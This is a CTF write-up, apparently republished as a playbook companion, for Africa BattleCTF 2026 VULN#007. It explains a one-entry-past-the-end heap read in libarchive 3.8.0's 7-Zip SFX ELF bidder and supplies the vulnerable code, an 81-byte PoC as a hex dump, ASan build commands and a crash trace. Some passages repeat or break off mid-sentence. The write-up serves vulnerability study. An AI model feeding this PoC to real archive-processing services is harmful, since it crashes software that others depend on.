# VULN#007 — libarchive 7-Zip SFX detection heap-buffer-overflow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-180949A5AE56FDA5`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: VULN007.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/VULN007.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

VULN#007 — 100 points. An archive-inspection service lists whatever archive file you send it. The handout is a libarchive-src.tar.gz containing an unmodified libarchive 3.8.0 checkout plus a minimal harness/harness.c. The remote service accepts a length-prefixed file, runs the harness on it, and reports whether the process crashed. A crash that matches the challenge's target bug returns the flag; any other crash is reported as a crash happened, but not the target one. The service is a crash oracle, so the goal is to find the one memory-safety bug the author selected, not merely any crash in libarchive.

## Concept

VULN#007 — 100 points. An archive-inspection service lists whatever archive file you send it. The handout is a libarchive-src.tar.gz containing an unmodified libarchive 3.8.0 checkout plus a minimal harness/harness.c. The remote service accepts a length-prefixed file, runs the harness on it, and reports whether the process crashed. A crash that matches the challenge's target bug returns the flag; any other crash is reported as a crash happened, but not the target one. The service is a crash oracle, so the goal is to find the one memory-safety bug the author selected, not merely any crash in libarchive.

## Objective

Reproduce the documented solution for VULN#007 — libarchive 7-Zip SFX detection heap-buffer-overflow and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Handout
- The ELF gate
- The bug
- PoC

## Tools

python, file

## Phases

### analysis: Handout

harness.c is the idiomatic libarchive read path used by bsdtar/bsdunzip for listing: Only archive_read_next_header() is exercised — data decompression is not. The source tree is byte-identical to the upstream v3.8.0 release (the only additions are harness/ and a few test fixtures that are not part of the release tarball).

```c
struct archive *a = archive_read_new();
archive_read_support_filter_all(a);
archive_read_support_format_all(a);

int r = archive_read_open_memory(a, buf, (size_t)len);
if (r != ARCHIVE_OK) { /* "not valid" */ }

struct archive_entry *entry;
while ((r = archive_read_next_header(a, &entry)) == ARCHIVE_OK) {
    fprintf(stderr, "entry: %s\n", archive_entry_pathname(entry));
    if (++count > 1000) break;
}
```

### analysis: The ELF gate

The first surprise is that ordinary archives are rejected: The service only runs the harness when the input is a valid ELF executable. This is not an accident: the target is libarchive's self-extracting archive (SFX) support, where an ELF (or PE) stub is followed by an embedded archive. libarchive's 7-Zip bidder recognises a leading \x7fELF, parses the ELF section headers, and then searches for the 7z\xbc\xaf\x27\x1c signature after the .data section. The gate can be confirmed with hybrids: a no

**Expected:** zip  -> status: not valid
tar  -> status: not valid
iso  -> status: not valid
7z   -> status: not valid
ELF  -> status: no crash

### analysis: The bug

In libarchive/archive_read_support_format_7zip.c, find_elf_data_sec() reads the ELF section table to locate the .shstrtab and .data sections. For 32-bit ELF the relevant code is: The validation uses e_shnum < e_shstrndx, which allows e_shstrndx == e_shnum. The section table read-ahead covers exactly e_shnum * e_shentsize bytes, but the code then reads the strtab_offset/strtab_size fields at index e_shstrndx, i.e. one full section entry past the end of the table. When the table sits at the end of

```c
e_shoff     = dec32(h + 0x20);
e_shentsize = dec16(h + 0x2E);
e_shnum     = dec16(h + 0x30);
e_shstrndx  = dec16(h + 0x32);

if (e_shnum < e_shstrndx || e_shentsize < 0x18)
    break;

if (__archive_read_seek(a, e_shoff, SEEK_SET) < 0)
    break;
h = __archive_read_ahead(a, (size_t)e_shnum * (size_t)e_shentsize, NULL);
if (h == NULL)
    break;

strtab_offset = (*dec32)(h + e_shstrndx * e_shentsize + 0x10);
strtab_size   = (*dec32)(h + e_shstrndx * e_shentsize + 0x14);
```

### analysis: PoC

The 81-byte sample from issue #2765 is an ELF32 SFX that hits the exact read: strtab_size is read at h + 1*0x49 + 0x14 = h + 93 while the file (and the harness's malloc) is only 81 bytes, so the read lands 12 bytes past the allocation.

**Expected:** $ xxd poc_issue2765.elf
00000000: 7f45 4c46 0101 0100 6000 0008 4000 0000  .ELF....`...@...
00000010: 0000 0000 3200 0000 3400 2000 0100 0000  ....2...4. .....
00000020: 0000 0000 0000 0000 0000 0000 0047 4900  .............GI.
00000030: 0100 0100 0000 504b 0070 ff7f 0000 0000  ......PK.p......
00000040: 0000 0000 0800 0000 b801 0000 00cd 8000  ................
00000050: 00                                       .

### analysis: Local verification

Build 3.8.0 with ASan and run the harness: The crash happens during bidding, before any 7-Zip header is parsed, so no valid 7z structure is needed beyond the ELF stub.

```bash
cmake -S libarchive-src/src -B build \
  -DCMAKE_BUILD_TYPE=Debug \
  -DCMAKE_C_FLAGS="-fsanitize=address -fno-omit-frame-pointer -g -O1" \
  -DENABLE_TEST=OFF
cmake --build build -j"$(nproc)" --target archive_static
gcc -fsanitize=address -g -O1 -Ilibarchive-src/src/libarchive \
  -o harness libarchive-src/src/harness/harness.c \
  build/libarchive/libarchive.a -lz -lbz2 -llzma -llz4 -lcrypto -lpthread
./harness poc_issue2765.elf
```

**Expected:** ==124619==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7bd9311e007c
READ of size 1 at 0x7bd9311e007c thread T0
    #0 archive_le32dec           archive_endian.h:119
    #1 find_elf_data_sec         archive_read_support_format_7zip.c:809
    #2 archive_read_format_7zip_bid  archive_read_support_format_7zip.c:557
    #3 choose_format             archive_read.c:703
    #4 archive_read_open1        archive_read.c:516
    #5 archive_read_open_memory2 archive_read_open_memory.c:86
    #6 archive_read_open_memory  archive_read_open_memory.c:58
    #7 main                      harness.c:47

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `VULN007.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/VULN007.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
